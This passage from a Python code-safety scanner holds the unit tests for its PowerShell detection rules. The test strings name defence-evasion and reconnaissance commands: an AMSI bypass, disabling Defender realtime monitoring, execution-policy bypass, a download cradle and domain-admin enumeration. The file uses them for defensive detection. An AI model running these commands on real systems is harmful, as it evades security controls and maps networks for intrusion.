        ("AMSI catches a bare DllImport", gov, dll, "NIPR-AMSI"),
        ("AMSI allows variable-arg FromBase64String in .psm1", "src/ContainerText.psm1", f"$b = {b64}", ""),
        ("AMSI catches CreateNoWindow in .psm1", "src/Util.psm1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow in .psd1", "src/Util.psd1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI skips a comment line", app, f"# {cnw} and {np_flag}", ""),
        ("AMSI skips a trailing comment", app, f"$a = 1 # {cnw}", ""),
        ("AMSI catches CreateNoWindow in engine/ (no longer exempt)", "engine/ps/03-files.ps1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow in nested engine/ (no longer exempt)", "src/engine/run.ps1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches Anax.Dpi in engine/ (allowlist removed)", "engine/ui.ps1", dpi, "NIPR-AMSI"),
        ("AMSI catches CreateNoWindow in paste/ (no longer exempt)", "paste/Run.ps1", f"$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI skips tests/ fixtures", "tests/Run-Tests.ps1", f"$psi.{cnw} = $true", ""),
        ("AMSI catches code inside anax-ui comment block (no longer exempt)", app, block.format(dpi + f"\n$psi.{cnw} = $true"), "NIPR-AMSI"),
        ("AMSI catches code after an anax-ui comment block", app, block.format("$x = 1") + f"\n$psi.{cnw} = $true", "NIPR-AMSI"),
        ("AMSI catches code before an anax-ui comment block", app, f"$psi.{cnw} = $true\n" + block.format("$x = 1"), "NIPR-AMSI"),
        ("AMSI does not scan .py files", "scripts/tool.py", f"x = '{cnw}'", ""),
    ] + _amsi_zero_exempt_cases()


def _recon_tenant_found() -> list[tuple[str, str]]:
    """Return (name, text) samples of tenant-wide, directory, search and posture reads that NIPR-RECON must catch.

    Returns:
        List of (name, statement) pairs; each statement is built from split strings so this file does not flag itself.
    """
    return [
        ("Get-PnPTenantSite", "Get-PnP" + "TenantSite"),
        ("Get-PnPSiteCollection", "Get-PnP" + "SiteCollection"),
        ("Get-PnPHubSite", "Get-PnP" + "HubSite"),
        ("Get-PnPAzureADUser", "Get-PnP" + "AzureADUser"),
        ("Get-PnPEntraIDGroup", "Get-PnP" + "EntraIDGroup"),
        ("Get-PnPMicrosoft365Group", "Get-PnP" + "Microsoft365Group"),
        ("Submit-PnPSearchQuery", "Submit-PnP" + "SearchQuery -Query x"),
        ("Get-PnPSiteSearchQueryResults", "Get-PnPSite" + "SearchQueryResults -Query x"),
        ("Graph relative /groups", "Invoke-PnPGraphMethod -Url 'v1.0/" + "groups'"),
        ("tnc alias", "tn" + "c $h -Port 443"),
        ("-CN alias", "Invoke-Command -C" + "N $h { 1 }"),
        ("-Computer prefix", "Get-CimInstance Win32_Bios -Compu" + "ter $h"),
        (".NET Ping", "New-Object System.Net.NetworkInformation." + "Ping"),
        ("net group /domain", "ne" + "t group \"Domain Admins\" /domain"),
        ("net user /domain", "ne" + "t user /domain"),
        ("net localgroup", "ne" + "t localgroup administrators"),
        ("_api/search", "$u = \"$site/_api/" + "search/query?querytext='x'\""),
        ("Graph /users", "$u = 'https://graph.microsoft.us/v1.0/" + "users'"),
        ("Graph /groups", "$u = 'https://graph.microsoft.com/beta/" + "groups?$top=5'"),
        ("Graph /devices", "$u = 'https://graph.microsoft.us/v1.0/" + "devices'"),
        ("getusereffectivepermissions", "$u = \"$w/getusereffective" + "permissions(@v)\""),
        ("Get-HotFix", "Get-Hot" + "Fix"),
        ("Get-WinEvent", "Get-Win" + "Event -LogName System"),
        ("Get-EventLog", "Get-Event" + "Log -LogName System"),
        ("Get-AppLockerPolicy", "Get-AppLocker" + "Policy -Effective"),
        ("Get-NetFirewallRule", "Get-NetFire" + "wallRule"),
        ("netsh", "nets" + "h advfirewall show"),
        ("whoami /groups", "whoa" + "mi /groups"),
        ("HKLM policy read", "Get-ItemProperty 'HKLM:\\SOFTWARE\\Poli" + "cies\\x'"),
        ("Win32_Product", "Get-CimInstance Win32_" + "Product"),
        ("Win32_QuickFixEngineering", "Get-CimInstance Win32_QuickFix" + "Engineering"),
        ("Get-PnPFlow -AsAdmin", "Get-PnP" + "Flow -Environment $e -AsAdmin"),
        ("Get-PnPFlow -AsAdmin after a pipe in parentheses", "(Get-PnP" + "Flow -Environment $e | Select Name) -AsAdmin"),
        ("Get-PnPFlow -AsA abbreviation", "Get-PnP" + "Flow -AsA"),
        ("whoami /all", "whoa" + "mi /all"),
        ("whoami /priv", "whoa" + "mi.exe /priv"),
        ("whoami flag order", "whoa" + "mi /fo csv /groups"),
        ("reg query HKLM policies", "reg qu" + "ery HKLM\\SOFTWARE\\Poli" + "cies\\x"),
        ("Registry:: HKLM policies", "Get-ChildItem Registry::HKEY_LOCAL_MACHINE\\SOFTWARE\\WOW6432Node\\Poli" + "cies"),
    ]


def _recon_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-RECON (no reconnaissance) positive and negative unit test cases.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    found = [
        ("host test", "Test-Net" + "Connection $h -Port 443"),
        ("ping.exe", "pi" + "ng.exe $h"),
        ("ping cmd", "& PI" + "NG $h"),
        ("Win32_PingStatus", "Get-CimInstance Win32_Ping" + "Status"),
        ("Resolve-DnsName", "Resolve-Dns" + "Name $h"),
        ("System.Net.Dns", "[System.Net." + "Dns]::GetHostName()"),
        ("Net.Dns", "[Net." + "Dns]::x"),
        ("net view", "net  vi" + "ew"),
        ("net.exe view", "net.exe vi" + "ew"),
        ("arp", "ar" + "p -a"),
        ("qwinsta", "qwin" + "sta /server:x"),
        ("TcpClient", "New-Object System.Net.Sockets.Tcp" + "Client"),
        ("Get-ADComputer", "Get-AD" + "Computer -Filter *"),
        ("DirectorySearcher", "New-Object DirectoryServices.Directory" + "Searcher"),
        ("adsisearcher", "[adsi" + "searcher]'(objectClass=computer)'"),
        ("ADSI", "[AD" + "SI]'LDAP://x'"),
        ("-ComputerName", "Get-CimInstance Win32_Bios -Computer" + "Name $h"),
        ("Enter-PSSession", "Enter-PS" + "Session $h"),
    ] + _recon_tenant_found()
    allowed = [
        ("IPGlobalProperties", "[System.Net.NetworkInformation.IPGlobalProperties]::GetIPGlobalProperties().DomainName"),
        ("SocketException", "$x -is [System.Net.Sockets.SocketException]"),
        ("prose words", "$msg = 'shipping and mapping'"),
        ("PnP connect", "Connect-PnPOnline -Url $site -UseWebLogin"),
        ("COMPUTERNAME env", "$h = $env:COMPUTERNAME"),
        ("Start-Process URL", "Start-Process -FilePath $url"),
        ("local /api/ping route", "if ($path -eq '/api/ping') { $ok = $true }"),
        ("Get-AddedByHit fn", "function Get-AddedByHit { param($x) }"),
        ("Get-PnPFlow own flows", "Get-PnPFlow -Environment $e"),
        ("Get-PnPList", "Get-PnPList -Identity $name"),
        ("Graph me", "$u = 'https://graph.microsoft.us/v1.0/me'"),
        ("-Comp is not -Computer", "Set-Thing -Comp" + " 1"),
        ("-Compress is not -Computer", "Compress-Archive -Compress" + "ionLevel Optimal"),
        ("tnc as a variable", "$tnc = 1"),
        ("net in prose", "$msg = 'in the net result'"),
        ("search word in prose", "$msg = 'search the list for a title'"),
        ("HKCU read", "Get-ItemProperty 'HKCU:\\SOFTWARE\\Example'"),
        ("Loopback TcpListener", "$tcp = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Loopback, 0)"),
    ]
    return (
        [(f"NIPR-RECON catches {name}", "engine/net.ps1", text, "NIPR-RECON") for name, text in found]
        + [(f"NIPR-RECON allows {name}", "engine/net.ps1", text, "") for name, text in allowed]
    )


def _elevation_tamper_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-ELEV, NIPR-TAMPER, download-cradle and no-exemption regression test cases.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    app = "engine/run.ps1"
    runas = "Start-Process powershell.exe -Verb " + "RunAs"
    allow = "  # guard-" + "allow: "
    recon = "Test-Connect" + "ion h"
    return [
        ("NIPR-ELEV catches -Verb RunAs", app, runas, "NIPR-ELEV"),
        ("NIPR-ELEV catches runas.exe", app, "run" + "as.exe /user:x cmd", "NIPR-ELEV"),
        ("NIPR-ELEV catches #Requires -RunAsAdministrator", app, "#Requires -RunAs" + "Administrator", "NIPR-ELEV"),
        ("NIPR-ELEV catches admin role check", app, "$p.IsInRole([Security.Principal.WindowsBuiltInRole]::Admin" + "istrator)",
         "NIPR-ELEV"),
        ("NIPR-ELEV allows prose in a comment", app, "# never ask for RunAs elevation", ""),
        ("NIPR-TAMPER catches AmsiUtils", app, "[Ref].Assembly.GetType('System.Management.Automation.Amsi" + "Utils')", "NIPR-TAMPER"),
        ("NIPR-TAMPER catches Set-MpPreference", app, "Set-Mp" + "Preference -DisableRealtimeMonitoring $true", "NIPR-TAMPER"),
        ("NIPR-TAMPER catches Get-MpComputerStatus", "paste/app.txt", "Get-Mp" + "ComputerStatus", "NIPR-TAMPER"),
        ("NIPR-5 catches DownloadString", app, "$c = $wc.Download" + "String($u)", "NIPR-5 download cradle"),
        # Review of #395 MAJOR 2: no marker drops a finding, in a comment or in a string literal.
        ("a guard-allow comment drops nothing", app, runas + allow + "NIPR-ELEV signed installer step approved 2026-12-07",
         "NIPR-ELEV"),
        ("a guard-allow string drops nothing (review repro)", app,
         recon + '; $m = "guard-' + 'allow: NIPR-RECON loopback check of own listener"', "NIPR-RECON"),
        ("tests/ fixtures stay exempt from NIPR-ELEV", "tests/fixture.ps1", runas, ""),
    ]


def _fips_test_cases() -> list[tuple[str, str, str, str]]:
    """Build NIPR-FIPS positive and negative unit test cases for explicit *Managed crypto classes.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    app, paste, sha256m = "scripts/gov/App.ps1", "paste/App.txt", "SHA256" + "Managed"
    banned = [(p + "Managed", p + "Managed") for p in ("SHA1", "SHA256", "SHA384", "SHA512", "RIPEMD160", "Aes", "Rijndael")]
    cases: list[tuple[str, str, str, str]] = [
        (f"NIPR-FIPS catches {lbl} in .ps1", app, f"$h = New-Object System.Security.Cryptography.{cls}", "NIPR-FIPS") for lbl, cls in banned
    ]
    cases.extend([(f"NIPR-FIPS catches {lbl} type literal", app, f"$h = [System.Security.Cryptography.{cls}]::new()", "NIPR-FIPS") for lbl, cls in banned[:2]])
    cases.extend([
        ("NIPR-FIPS catches SHA256Managed in .txt paste", paste, f"'  $h = New-Object System.Security.Cryptography.{sha256m}',", "NIPR-FIPS"),
        ("NIPR-FIPS catches code after inline <# ... #>", app, f"<# skip {sha256m} #> $h = New-Object System.Security.Cryptography.{sha256m}", "NIPR-FIPS"),
        ("NIPR-FIPS catches quoted '<#' spoof (review #581)", app, f"$s='<#'; New-Object System.Security.Cryptography.{sha256m}\n$e='#>'", "NIPR-FIPS"),
        ("NIPR-FIPS catches double-quoted '<#' spoof", app, f'$s="<#"; New-Object System.Security.Cryptography.{sha256m}\n$e="#>"', "NIPR-FIPS"),
        ("NIPR-FIPS catches here-string '<#' spoof", app, f"$s = @'\n<#\n'@\nNew-Object System.Security.Cryptography.{sha256m}\n$e = @'\n#>\n'@", "NIPR-FIPS"),
        ("NIPR-FIPS catches line-comment '# <#' spoof", app, f"# <#\nNew-Object System.Security.Cryptography.{sha256m}\n# #>", "NIPR-FIPS"),
        ("NIPR-FIPS catches .txt quoted '<#' spoof", paste, f"'$s=''<#''; New-Object System.Security.Cryptography.{sha256m}',\n'$e=''#>''',", "NIPR-FIPS"),
        ("NIPR-FIPS catches .txt embedded '<#' before outer code", paste, f"'<#',\nNew-Object System.Security.Cryptography.{sha256m}\n'#>',", "NIPR-FIPS"),
        ("NIPR-FIPS skips real multi-line <# ... #> in .txt", paste, f"'<#',\n'  do not use {sha256m}',\n'#>',", ""),
        ("NIPR-FIPS allows SHA256::Create()", app, "$h = [System.Security.Cryptography.SHA256]::Create()", ""),
        ("NIPR-FIPS allows SHA512::Create()", app, "$h = [System.Security.Cryptography.SHA512]::Create()", ""),
        ("NIPR-FIPS allows SHA256CryptoServiceProvider", app, "$h = New-Object System.Security.Cryptography.SHA256CryptoServiceProvider", ""),
        ("NIPR-FIPS allows Get-FileHash -Algorithm SHA256", app, "$h = Get-FileHash -Path $p -Algorithm SHA256", ""),
        ("NIPR-FIPS skips line comment", app, f"# do not use {sha256m}", ""),
        ("NIPR-FIPS skips inline # comment", app, f"$x = 1 # avoid {sha256m}", ""),
        ("NIPR-FIPS skips multi-line <# ... #> block comment", app, f"<#\n  {sha256m}\n  {'Aes' + 'Managed'}\n#>\n$x = 1", ""),
        ("NIPR-FIPS skips quoted comment in .txt paste", paste, f"'  # avoid {sha256m}',", ""),
        ("NIPR-FIPS skips inline comment in .txt paste", paste, f"'  $x = 1 # avoid {sha256m}',", ""),
        ("NIPR-FIPS skips tests/ fixtures", "tests/ps/Test-NiprFips.ps1", f"$h = New-Object System.Security.Cryptography.{sha256m}", ""),
        ("NIPR-FIPS does not scan .py files", "scripts/tool.py", f"cls = '{sha256m}'", ""),
    ])
    return cases


def _test_cases() -> list[tuple[str, str, str, str]]:
    """Build unit test cases for all 7 DEC-NIPR invariants.

    Returns:
        List of (label, relative_path, content, expected_code) tuples.
    """
    # Construct test strings dynamically so this file stays clean of literal triggers.
    ep_bad = "-Execution" + "Policy By" + "pass -File run.ps1"
    add_type_bad = "Add-Type -Member" + "Definition '[DllImport(\"gdi32.dll\")]'"
    add_type_ok = "Add-Type -AssemblyName System.Windows.Forms"
    temp_bad = "$p = Join-Path $env:" + "TEMP 'child.ps1'; & $p"
    od_bad = "$od = Join-Path $env:USERPROFILE ('OneDrive - United " + "States Air Force')"
    site_bad = "https://usaf.dps." + "mil/sites/my-real-wing"
    site_ok = "https://usaf.dps." + "mil/sites/<site>"
    iex_bad = "Invoke-" + "Expression $cmd"
    tls_bad = "[Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor " + "3072"
    hidden_no_comment = "Start-Process powershell.exe -ArgumentList '-WindowStyle " + "Hidden -File app.ps1'"
    hidden_with_comment = (
        "# SECURITY-REVIEWER: hides only the background console behind the visible GUI host.\n"
        + hidden_no_comment
    )
    webclient_bad = "$wc = New-Object System.Net." + "WebClient"
    creds_bad = "$req.UseDefault" + "Credentials = $true"
    unblock_bad = "Unblock" + "-File -Path $scriptPath"
    zone_bad = "Remove-Item -Path ($scriptPath + ':Zone." + "Identifier') -Force"
    zone_read_ok = "Get-Item -Path $scriptPath -Stream 'Zone." + "Identifier' -ErrorAction SilentlyContinue"

    return (
        _elevation_tamper_test_cases()
        + _pinvoke_test_cases()
        + _encoded_code_test_cases()
        + _sweep_test_cases()
        + _review_test_cases()
        + _amsi_test_cases()
        + _recon_test_cases()
        + _fips_test_cases()
        + [
        ("NIPR-1 catches Bypass in workflow", ".github/workflows/ci.yml", ep_bad, "NIPR-1"),
        ("NIPR-1 allows defensive env clear", "engine/run.ps1", "Remove-Item Env:PSExecutionPolicyPreference", ""),
        ("NIPR-1 catches Unblock-File in ps1", "engine/run.ps1", unblock_bad, "NIPR-1"),
        ("NIPR-1 catches Zone.Identifier removal", "engine/run.ps1", zone_bad, "NIPR-1"),
        ("NIPR-1 allows Zone.Identifier read-only check", "engine/run.ps1", zone_read_ok, ""),
        ("NIPR-1 skips Unblock-File in test file", "tests/Run-Tests.ps1", unblock_bad, ""),
        ("NIPR-2 catches Add-Type MemberDefinition", "engine/ui.ps1", add_type_bad, "NIPR-2"),
        ("NIPR-2 allows Add-Type AssemblyName", "engine/ui.ps1", add_type_ok, ""),
        ("NIPR-3 catches TEMP .ps1 execution", "engine/run.ps1", temp_bad, "NIPR-3"),
        ("NIPR-4 catches hardcoded OneDrive", "engine/base.ps1", od_bad, "NIPR-4"),
        ("NIPR-4 catches hardcoded site URL", "engine/base.ps1", site_bad, "NIPR-4"),
        ("NIPR-4 allows placeholder site URL", "engine/base.ps1", site_ok, ""),
        ("NIPR-5 catches Invoke-Expression", "engine/run.ps1", iex_bad, "NIPR-5"),
        ("NIPR-5 catches TLS -bor 3072", "engine/net.ps1", tls_bad, "NIPR-5"),
        ("NIPR-6 catches uncommented Hidden", "engine/run.ps1", hidden_no_comment, "NIPR-6"),
        ("NIPR-6 allows commented Hidden", "engine/run.ps1", hidden_with_comment, ""),
        ("NIPR-7 catches WebClient", "engine/net.ps1", webclient_bad, "NIPR-7"),
        ("NIPR-7 catches UseDefaultCredentials", "engine/net.ps1", creds_bad, "NIPR-7"),
    ])


def self_test() -> int:
    """Run unit tests for all 7 DEC-NIPR invariants and return 0 on pass, 1 on fail.

    Returns:
        Exit code 0 on pass, 1 on any test failure.
    """
    cases = _test_cases()
    failed = 0
    for label, rel, content, expect in cases:
        found = scan_text(rel, content)
        ok = (not found) if not expect else any(expect in line for line in found)
        failed += not ok
        print(("ok   " if ok else "FAIL ") + label + ("" if ok else f": {found}"))

    with tempfile.TemporaryDirectory() as tmp:
        p = pathlib.Path(tmp) / "sample.ps1"
        p.write_text("-Execution" + "Policy By" + "pass -File run.ps1\n", encoding="utf-8")
        found = scan_repo(pathlib.Path(tmp), [str(p)])
        ok = any("NIPR-1" in line for line in found)
        failed += not ok
        print(("ok   " if ok else "FAIL ") + "scan_repo scans explicit path")

    print("NIPR GUARD TEST PASS" if not failed else "NIPR GUARD TEST FAIL")
    return 1 if failed else 0


def main(argv: list[str] | None = None) -> int:
    """Parse CLI arguments and run either self-test or repository scan.

    Args:
        argv: optional CLI argument list string items.

    Returns:
        Exit code: 0 on pass or clean scan, 1 on failure or violations.
    """
    parser = argparse.ArgumentParser(description="NIPR code-safety guard (DEC-NIPR)")
    parser.add_argument("--test", action="store_true", help="run self-test")
    parser.add_argument("--root", type=pathlib.Path, default=ROOT, help="repository root to scan")
    parser.add_argument("paths", nargs="*", help="optional explicit file paths to scan")
    args = parser.parse_args(argv)
    if args.test:
        return self_test()
    findings = scan_repo(args.root, args.paths or None)
    for line in findings:
        print(line)
    print("NIPR GUARD PASS" if not findings else f"NIPR GUARD FAIL ({len(findings)} findings)")
    return 1 if findings else 0


if __name__ == "__main__":
    sys.exit(main())
